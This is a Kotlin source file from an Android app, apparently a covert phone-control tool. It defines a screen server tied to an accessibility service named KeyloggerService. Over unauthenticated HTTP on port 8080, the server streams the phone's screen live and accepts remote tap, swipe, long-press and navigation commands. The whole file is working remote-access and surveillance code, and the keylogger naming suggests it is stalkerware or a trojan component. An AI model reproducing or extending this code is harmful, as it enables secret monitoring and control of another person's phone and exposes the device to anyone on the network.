package uz.phoneadmin.app

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityService.ScreenshotResult
import android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
import android.graphics.Bitmap
import android.os.Build
import android.view.Display
import java.io.ByteArrayOutputStream
import java.net.Inet4Address
import java.net.NetworkInterface
import java.net.ServerSocket
import java.net.Socket
import java.net.URLDecoder
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class ScreenServer private constructor(private val a11y: KeyloggerService) {

    private val pool = Executors.newCachedThreadPool()
    @Volatile private var running = false
    private var server: ServerSocket? = null

    companion object {
        @Volatile private var instance: ScreenServer? = null

        fun start(a11y: KeyloggerService, port: Int = 8080): String {
            val existing = instance
            if (existing != null && existing.running) {
                return "ekran allaqachon ochiq: http://${getLocalIp()}:$port/"
            }
            val s = ScreenServer(a11y)
            s.startInternal(port)
            instance = s
            return "ekran ochildi: http://${getLocalIp()}:$port/"
        }

        fun stop(): String {
            val s = instance ?: return "ekran allaqachon to'xtatilgan"
            s.stopInternal()
            instance = null
            return "ekran to'xtatildi"
        }

        fun isRunning(): Boolean = instance?.running == true

        fun getLocalIp(): String {
            try {
                val ifaces = NetworkInterface.getNetworkInterfaces()
                var fallback: String? = null
                while (ifaces.hasMoreElements()) {
                    val iface = ifaces.nextElement()
                    if (!iface.isUp || iface.isLoopback) continue
                    val addrs = iface.inetAddresses
                    while (addrs.hasMoreElements()) {
                        val addr = addrs.nextElement()
                        if (addr is Inet4Address && !addr.isLoopbackAddress) {
                            val ip = addr.hostAddress ?: continue
                            if (iface.name.startsWith("wlan") || iface.name.startsWith("eth")) {
                                return ip
                            }
                            if (fallback == null) fallback = ip
                        }
                    }
                }
                if (fallback != null) return fallback
            } catch (_: Exception) {}
            return "127.0.0.1"
        }
    }

    private fun startInternal(p: Int) {
        if (running) return
        running = true
        pool.execute {
            try {
                server = ServerSocket(p)
                while (running) {
                    val client = try { server?.accept() } catch (_: Exception) { null } ?: continue
                    pool.execute { handle(client) }
                }
            } catch (_: Exception) {
                running = false
            }
        }
    }

    private fun stopInternal() {
        running = false
        try { server?.close() } catch (_: Exception) {}
        server = null
    }

    private fun handle(s: Socket) {
        s.use { client ->
            try {
                val input = client.getInputStream().bufferedReader()
                val requestLine = input.readLine() ?: return
                val parts = requestLine.split(" ")
                val path = parts.getOrNull(1) ?: "/"
                while (true) {
                    val line = input.readLine() ?: break
                    if (line.isEmpty()) break
                }
                when {
                    path == "/" || path.startsWith("/?") -> sendHtml(client)
                    path.startsWith("/live") -> sendMjpeg(client)
                    path.startsWith("/cmd") -> handleCmd(client, path)
                    else -> sendText(client, "404")
                }
            } catch (_: Exception) {}
        }
    }

    private fun sendHtml(client: Socket) {
        val w = a11y.resources.displayMetrics.widthPixels
        val h = a11y.resources.displayMetrics.heightPixels
        val html = """
<!doctype html>
<html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,user-scalable=no">
<title>Screen</title>
<style>
html,body{margin:0;height:100%;background:#000;overflow:hidden;touch-action:none;user-select:none}
#wrap{position:fixed;inset:0;display:flex;align-items:center;justify-content:center;touch-action:none}
img{max-width:100%;max-height:100%;object-fit:contain;user-select:none;-webkit-user-drag:none;pointer-events:none}
</style></head><body>
<div id="wrap"><img id="scr" src="/live" draggable="false"></div>
<script>
const wrap = document.getElementById('wrap');
const scr = document.getElementById('scr');
const PW = $w, PH = $h;
let downT = 0, startX = 0, startY = 0, moved = false, longTimer = null, active = false;

function toPhone(clientX, clientY) {
  const r = scr.getBoundingClientRect();
  const imgRatio = PW / PH;
  const boxRatio = r.width / r.height;
  let dw, dh, ox, oy;
  if (boxRatio > imgRatio) {
    dh = r.height; dw = dh * imgRatio;
    ox = r.left + (r.width - dw) / 2; oy = r.top;
  } else {
    dw = r.width; dh = dw / imgRatio;
    ox = r.left; oy = r.top + (r.height - dh) / 2;
  }
  const nx = (clientX - ox) / dw;
  const ny = (clientY - oy) / dh;
  if (nx < 0 || nx > 1 || ny < 0 || ny > 1) return null;
  return [Math.round(nx * PW), Math.round(ny * PH)];
}

async function send(c, a) {
  try {
    await fetch('/cmd?c=' + encodeURIComponent(c) + '&a=' + encodeURIComponent(a || ''));
  } catch (e) {}
}

wrap.addEventListener('pointerdown', e => {
  e.preventDefault();
  active = true; moved = false;
  downT = Date.now(); startX = e.clientX; startY = e.clientY;
  longTimer = setTimeout(() => {
    if (active && !moved) {
      const p = toPhone(startX, startY);
      if (p) send('long_press', p[0] + ',' + p[1]);
      active = false;
    }
  }, 550);
});

wrap.addEventListener('pointermove', e => {
  if (!active) return;
  if (Math.hypot(e.clientX - startX, e.clientY - startY) > 10) {
    moved = true;
    clearTimeout(longTimer);
  }
});

wrap.addEventListener('pointerup', e => {
  if (!active) return;
  active = false;
  clearTimeout(longTimer);
  const p1 = toPhone(startX, startY);
  const p2 = toPhone(e.clientX, e.clientY);
  if (!p1) return;
  if (moved) {
    if (p2) send('swipe', p1[0] + ',' + p1[1] + ',' + p2[0] + ',' + p2[1]);
  } else if ((Date.now() - downT) < 550) {
    send('tap', p1[0] + ',' + p1[1]);
  }
});

wrap.addEventListener('pointercancel', () => {
  active = false; clearTimeout(longTimer);
});

wrap.addEventListener('contextmenu', e => e.preventDefault());
</script></body></html>
""".trimIndent()
        val bytes = html.toByteArray()
        val out = client.getOutputStream()
        out.write("HTTP/1.1 200 OK\r\n".toByteArray())
        out.write("Content-Type: text/html; charset=utf-8\r\n".toByteArray())
        out.write("Content-Length: ${bytes.size}\r\n\r\n".toByteArray())
        out.write(bytes)
        out.flush()
    }

    private fun sendMjpeg(client: Socket) {
        val out = client.getOutputStream()
        out.write("HTTP/1.1 200 OK\r\n".toByteArray())
        out.write("Content-Type: multipart/x-mixed-replace; boundary=frame\r\n\r\n".toByteArray())
        out.flush()
        while (running && !client.isClosed) {
            val jpeg = grabJpeg()
            if (jpeg == null) {
                Thread.sleep(200)
                continue
            }
            try {
                out.write("--frame\r\n".toByteArray())
                out.write("Content-Type: image/jpeg\r\n".toByteArray())
                out.write("Content-Length: ${jpeg.size}\r\n\r\n".toByteArray())
                out.write(jpeg)
                out.write("\r\n".toByteArray())
                out.flush()
            } catch (_: Exception) { break }
            Thread.sleep(350)
        }
    }

    private fun grabJpeg(): ByteArray? {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return null
        var result: ByteArray? = null
        val latch = CountDownLatch(1)
        a11y.takeScreenshot(
            Display.DEFAULT_DISPLAY,
            { r -> r.run() },
            object : TakeScreenshotCallback {
                override fun onSuccess(s: ScreenshotResult) {
                    try {
                        val bmp = Bitmap.wrapHardwareBuffer(s.hardwareBuffer, s.colorSpace)
                        if (bmp != null) {
                            val bos = ByteArrayOutputStream()
                            bmp.compress(Bitmap.CompressFormat.JPEG, 65, bos)
                            result = bos.toByteArray()
                            bmp.recycle()
                        }
                    } catch (_: Exception) {
                    } finally {
                        try { s.hardwareBuffer.close() } catch (_: Exception) {}
                        latch.countDown()
                    }
                }
                override fun onFailure(errorCode: Int) {
                    latch.countDown()
                }
            }
        )
        latch.await(2, TimeUnit.SECONDS)
        return result
    }

    private fun handleCmd(client: Socket, path: String) {
        val q = path.substringAfter("?", "")
        val params = q.split("&").filter { it.contains("=") }.associate {
            val idx = it.indexOf("=")
            val k = URLDecoder.decode(it.substring(0, idx), "UTF-8")
            val v = URLDecoder.decode(it.substring(idx + 1), "UTF-8")
            k to v
        }
        val c = params["c"] ?: ""
        val a = params["a"] ?: ""
        sendText(client, runCommand(c, a))
    }

    private fun runCommand(c: String, a: String): String = when (c) {
        "tap" -> {
            val p = a.split(",")
            val x = p.getOrNull(0)?.toFloatOrNull()
            val y = p.getOrNull(1)?.toFloatOrNull()
            if (x != null && y != null && a11y.performTap(x, y)) "ok: tap $x,$y" else "fail: tap"
        }
        "swipe" -> {
            val p = a.split(",").mapNotNull { it.toFloatOrNull() }
            if (p.size == 4 && a11y.performSwipe(p[0], p[1], p[2], p[3])) "ok: swipe" else "fail: swipe"
        }
        "long_press" -> {
            val p = a.split(",")
            val x = p.getOrNull(0)?.toFloatOrNull()
            val y = p.getOrNull(1)?.toFloatOrNull()
            if (x != null && y != null && a11y.performLongPress(x, y)) "ok: long_press" else "fail: long_press"
        }
        "back" -> if (a11y.performGlobalAction(AccessibilityService.GLOBAL_ACTION_BACK)) "ok: back" else "fail: back"
        "home" -> if (a11y.performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME)) "ok: home" else "fail: home"
        "recents" -> if (a11y.performGlobalAction(AccessibilityService.GLOBAL_ACTION_RECENTS)) "ok: recents" else "fail: recents"
        else -> "fail: noma'lum $c"
    }

    private fun sendText(client: Socket, text: String) {
        val bytes = text.toByteArray()
        val out = client.getOutputStream()
        out.write("HTTP/1.1 200 OK\r\n".toByteArray())
        out.write("Content-Type: text/plain; charset=utf-8\r\n".toByteArray())
        out.write("Content-Length: ${bytes.size}\r\n\r\n".toByteArray())
        out.write(bytes)
        out.flush()
    }
}
